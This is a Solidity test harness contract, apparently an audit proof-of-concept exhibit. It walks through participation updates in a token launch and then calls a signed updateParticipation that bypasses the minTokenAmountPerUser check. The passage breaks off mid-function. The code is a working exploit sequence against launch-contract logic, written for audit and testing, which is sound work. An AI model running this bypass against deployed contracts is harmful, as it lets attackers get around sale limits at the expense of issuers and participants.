// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_128_L06_r1 is ExhibitHarness {
    bytes32 private constant GROUP = bytes32("L06_GROUP");
    bytes32 private constant USER_ID = bytes32("L06_USER");
    bytes32 private constant PART_A = bytes32("L06_A");
    bytes32 private constant PART_A0 = bytes32("L06_A0");
    bytes32 private constant PART_A1 = bytes32("L06_A1");
    bytes32 private constant PART_A2 = bytes32("L06_A2");
    bytes32 private constant PART_B = bytes32("L06_B");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _attacker(user1);
        _protocol(address(launch));

        vm.prank(user1);
        currency.approve(address(launch), type(uint256).max);

        _createGroup();
        _participate(PART_A, 1000e18);
        _update(PART_A, PART_A0, 0);
        _participate(PART_B, 800e18);
        _update(PART_A0, PART_A1, 1200e18);

        _raiseMin(1000e18);

        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            prevLaunchParticipationId: PART_A1,
            newLaunchParticipationId: PART_A2,
            userId: USER_ID,
            userAddress: user1,
            tokenAmount: 999e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        bytes memory data = abi.encodeWithSelector(Launch.updateParticipation.selector, req, sig);

        vm.startPrank(user1);
        bool ok = _bypass("update participation below minTokenAmountPerUser", address(launch), data);
        vm.stopPrank();

       